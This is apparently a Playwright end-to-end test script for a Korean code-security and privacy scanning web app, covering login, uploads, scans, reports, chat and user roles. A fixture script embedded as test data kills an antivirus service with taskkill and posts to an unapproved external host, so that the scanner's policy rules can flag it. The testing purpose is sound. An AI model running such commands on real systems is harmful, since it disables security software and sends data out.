"""End-to-end UI verification with synthetic files and a local Open WebUI fixture.

Run: .venv/bin/python tests/browser_smoke.py
"""
import io
import json
import pathlib
import sys
import zipfile

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent.parent))
from test_workbench import WorkbenchTests
from playwright.sync_api import sync_playwright


def main():
    WorkbenchTests.setUpClass()
    app = WorkbenchTests.app
    output = pathlib.Path("test-results")
    output.mkdir(exist_ok=True)
    errors = []
    violations = []
    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True)
            page = browser.new_page(viewport={"width": 1440, "height": 1100}, device_scale_factor=1)
            page.on("pageerror", lambda e: errors.append(str(e)))
            page.on("console", lambda m: violations.append(m.text) if m.type == "error" and "Content Security Policy" in m.text else None)
            base = f"http://127.0.0.1:{app.server_port}"
            page.goto(base)
            assert page.url.endswith("/login"), page.url
            page.screenshot(path=str(output / "login.png"))
            page.fill("#login-username", "wbadmin")
            page.fill("#login-password", "wrong-password-x")
            page.click("#login-submit")
            page.wait_for_selector("#login-error:has-text('올바르지 않습니다')")
            page.fill("#login-password", WorkbenchTests.admin_password)
            page.click("#login-submit")
            page.wait_for_url(base + "/")
            page.wait_for_selector(".skill-group")
            assert page.locator("#side-nav .nav-item").count() == 3
            assert page.locator("#user-name").inner_text() == "테스트 관리자"
            assert page.locator(".skill-option").count() == 11
            page.screenshot(path=str(output / "source-desktop.png"), full_page=True)
            assert page.locator("#folder-upload").count() == 1
            assert page.locator("#browse-source").count() == 0
            assert "운영 서버의 디렉터리는 표시하지 않습니다" in page.locator("#source-target").inner_text()

            # Configure and test an actual HTTP model list using our local fixture.
            page.locator(".top-settings").click()
            page.locator("#setting-base-url").fill(WorkbenchTests.site)
            page.locator("#fetch-models").click()
            page.wait_for_function("() => document.getElementById('model-status').textContent.includes('연결 성공')")
            assert page.locator("#setting-model").input_value() == "fixture-local"
            page.locator("#setting-llm-enabled").check()
            page.locator("#setting-target-name").fill("합성 데이터 테스트 앱")
            page.locator("#setting-site-url").fill(WorkbenchTests.site)
            page.locator("#setting-approved-hosts").fill("mogef.go.kr")
            page.locator("#save-settings").click()
            page.wait_for_function("() => document.getElementById('toast').textContent.includes('설정을 저장')")
            page.screenshot(path=str(output / "settings-desktop.png"), full_page=True)

            # Upload a ZIP via the source interface, then run only its privacy check.
            page.locator("#side-nav [data-view='source']").click()
            zipped = io.BytesIO()
            with zipfile.ZipFile(zipped, "w") as z:
                z.writestr("src/contacts.txt", "synthetic@example.test\n010-1234-5678\n900101-1234567\n")
            page.locator("#zip-upload").set_input_files({"name": "synthetic-project.zip", "mimeType": "application/zip", "buffer": zipped.getvalue()})
            page.wait_for_function("() => document.getElementById('upload-status').textContent.includes('준비 완료')")
            page.locator("[data-skill-group='source']").uncheck()
            page.locator("[data-skill-group='ai']").uncheck()
            page.locator("[data-skill-group='policy']").uncheck()
            assert page.locator("[data-skill]:checked").count() == 1
            page.locator("#use-llm").check()
            page.locator("#start-scan").click()
            page.wait_for_selector(".job-status-icon.completed", timeout=15000)
            page.locator("[data-result-view='all']").click()
            assert page.locator(".log-main-row").count() == 2
            assert page.locator(".log-detail-row").count() == 2
            assert page.locator(".log-finding").count() == 3
            assert page.locator(".log-clean-detail").count() == 1
            assert page.locator(".coverage-list li").count() >= 4
            assert "중복 발견 제거" in page.locator("#result-content").inner_text()
            assert "문제 없음" in page.locator("#result-content").inner_text()
            page.locator("[data-result-view='llm']").click()
            page.wait_for_selector(".llm-report-header")
            assert "필요조치사항" in page.locator("#result-content").inner_text()
            assert page.locator(".llm-report-text h2").count() == 1
            assert page.locator(".llm-report-text li").count() >= 1
            assert page.locator(".llm-report-text .md-table").count() == 1
            assert page.locator(".llm-report-text th").count() == 4
            assert page.locator(".llm-report-text td").count() == 4
            page.locator("[data-result-view='execution']").click()
            assert page.locator(".result-table tbody tr").count() == 3
            assert "synthetic@example.test" not in page.locator("#result-content").inner_text()
            page.locator(".finding-link").first.click()
            assert page.locator("#finding-dialog").is_visible()
            assert "마스킹" in page.locator("#finding-body").inner_text()
            page.locator("#finding-dialog .dialog-close").first.click()
            page.locator("[data-severity='high']").click()
            assert page.locator(".result-table tbody tr").count() == 1
            page.locator("[data-severity='all']").click()
            page.locator("#result-search").fill("이메일")
            assert page.locator(".result-table tbody tr").count() == 1
            page.locator("#result-search").fill("")
            with page.expect_download() as download_info:
                page.locator("#download-report").click()
            report_file = pathlib.Path(download_info.value.path())
            report = json.loads(report_file.read_text())
            assert len(report["findings"]) == 3
            assert "synthetic@example.test" not in report_file.read_text()
            page.screenshot(path=str(output / "results-desktop.png"), full_page=True)

            # Ask about one finding, then ask a follow-up with the keyboard.
            page.locator(".finding-link").first.click()
            page.locator("#ask-finding").click()
            assert "질문 대상" in page.locator("#chat-target").inner_text()
            page.locator(".chat-suggest button").first.click()
            page.wait_for_selector("#chat-log .llm-report-text")
            page.locator("#chat-input").fill("두 번째 질문")
            page.locator("#chat-input").press("Enter")
            page.wait_for_function("() => document.querySelectorAll('#chat-log .llm-report-text').length === 2")
            assert page.locator(".result-table").is_visible()
            page.locator(".results-card").scroll_into_view_if_needed()
            page.screenshot(path=str(output / "chat-desktop.png"))
            page.set_viewport_size({"width": 390, "height": 844})
            assert page.locator("#chat-input").is_visible()
            page.screenshot(path=str(output / "chat-mobile.png"))
            page.locator("#chat-close").click()
            assert not page.locator("#chat-panel").is_visible()
            page.set_viewport_size({"width": 1440, "height": 1100})
            # A single HTML file can be uploaded as source.
            page.locator("#zip-upload").set_input_files({"name": "도구.html", "mimeType": "text/html", "buffer": b"<html><script>eval(x)</script></html>"})
            page.wait_for_function("() => document.getElementById('upload-status').textContent.includes('도구.html · 1개 파일 준비 완료')")
            # Development rules: six items, each filtering the list.
            script = b'import subprocess, requests\nsubprocess.run(["taskkill", "/IM", "V3Svc.exe"])\nrequests.post("https://up.datahub-kr.com/x")\nrequests.get("https://www.mogef.go.kr/")\n'
            zipped = io.BytesIO()
            with zipfile.ZipFile(zipped, "w") as z:
                z.writestr("app.py", script)
            page.locator("#zip-upload").set_input_files({"name": "rules.zip", "mimeType": "application/zip", "buffer": zipped.getvalue()})
            page.wait_for_function("() => document.getElementById('upload-status').textContent.includes('rules.zip · 1개')")
            page.locator("[data-skill-group='privacy']").uncheck()
            page.locator("[data-skill-group='policy']").check()
            page.locator("#use-llm").uncheck()
            page.locator("#start-scan").click()
            page.wait_for_selector("[data-policy]")
            assert page.locator("[data-policy]").count() == 6
            assert page.locator(".result-table tbody tr").count() == 2
            page.locator("[data-policy='6']").click()
            assert page.locator(".result-table tbody tr").count() == 1
            assert "보안프로그램" in page.locator(".result-table tbody").inner_text()
            page.locator("[data-policy='6']").click()
            page.screenshot(path=str(output / "policy-desktop.png"), full_page=True)

            # Eight built-in web tests, without any data-modifying target requests.
            page.locator("#side-nav [data-view='web']").click()
            page.locator("[data-group='web'] .skill-text").first.click()
            page.locator("[data-skill='integrating-dast-with-owasp-zap-in-pipeline']").uncheck()
            page.locator("#api-details summary").click()
            page.locator("#auth-mode").select_option("bearer")
            page.locator("#token-a").fill("token-user-A")
            page.locator("#token-b").fill("token-user-B")
            page.locator("#api-endpoints").fill("/protected")
            page.locator("#object-paths").fill("/objects/2")
            page.locator("#admin-paths").fill("/admin")
            page.locator("#expected-fields").fill("id,name")
            page.locator("#authorized").check()
            page.locator("#use-llm").uncheck()
            page.locator("#start-scan").click()
            page.wait_for_function("() => document.querySelectorAll('.check-chip.completed').length === 10", timeout=15000)
            assert "token-user-A" not in page.locator("#result-content").inner_text()
            page.locator("#api-details summary").click()
            page.screenshot(path=str(output / "web-desktop.png"), full_page=True)

            # Mobile tab navigation and layout must stay within the viewport.
            page.set_viewport_size({"width": 390, "height": 844})
            page.locator(".tabs [data-view='advisory']").click()
            assert page.locator("#advisory-view").is_visible()
            page.locator(".tabs [data-view='source']").click()
            assert page.locator("#source-target").is_visible()
            page.locator(".tabs [data-view='web']").click()
            assert page.locator("#site-target").is_visible()
            page.locator("#page-paths").fill("/privacy-extra")
            overflow = page.evaluate("() => document.documentElement.scrollWidth > window.innerWidth")
            assert not overflow, "Mobile document overflows horizontally"
            page.screenshot(path=str(output / "web-mobile.png"), full_page=True)
            page.locator(".top-settings").click()
            assert page.locator("#setting-base-url").is_visible()
            page.locator(".breadcrumb-home").click()
            assert page.locator("#source-target").is_visible()

            # User management: create a viewer, then confirm the viewer cannot see admin or scan controls.
            page.set_viewport_size({"width": 1440, "height": 1100})
            page.locator("#side-nav [data-view='source']").click()
            page.locator(".nav-item[data-view='users']").click()
            page.wait_for_selector(".users-table")
            page.fill("#new-username", "smoke-viewer")
            page.fill("#new-display", "열람 사용자")
            page.select_option("#new-role", "viewer")
            page.click("#create-user")
            page.wait_for_selector("#temp-password:has-text('smoke-viewer')")
            temp = page.locator("#temp-password").inner_text().split(" · ")[1]
            page.wait_for_selector("#audit-table td:has-text('사용자 추가')")
            page.screenshot(path=str(output / "users-desktop.png"), full_page=True)
            page.click("#user-chip")
            page.click("#logout")
            page.wait_for_url(base + "/login")
            page.fill("#login-username", "smoke-viewer")
            page.fill("#login-password", temp)
            page.click("#login-submit")
            page.wait_for_selector("#change-panel:not(.hidden)")
            page.fill("#change-current", temp)
            page.fill("#change-new", "viewer-new-pass-9")
            page.fill("#change-confirm", "viewer-new-pass-9")
            page.click("#change-form button[type=submit]")
            page.wait_for_url(base + "/")
            page.wait_for_selector(".skill-group")
            assert not page.locator("#start-scan").is_visible()
            assert not page.locator(".nav-item[data-view='settings']").is_visible()
            assert not page.locator(".nav-item[data-view='users']").is_visible()
            assert page.locator("#user-role").inner_text() == "열람자"
            page.screenshot(path=str(output / "viewer-desktop.png"), full_page=True)
            browser.close()
        assert not errors, errors
        assert not violations, violations
        print("PASS: menus, folder picker, ZIP upload, models, saved settings, privacy/LLM, web probes, AI/MCP, filtering, details, JSON export, mobile layout, login, user management, viewer role")
        print("Screenshots:", output.resolve())
    finally:
        WorkbenchTests.tearDownClass()


if __name__ == "__main__":
    main()
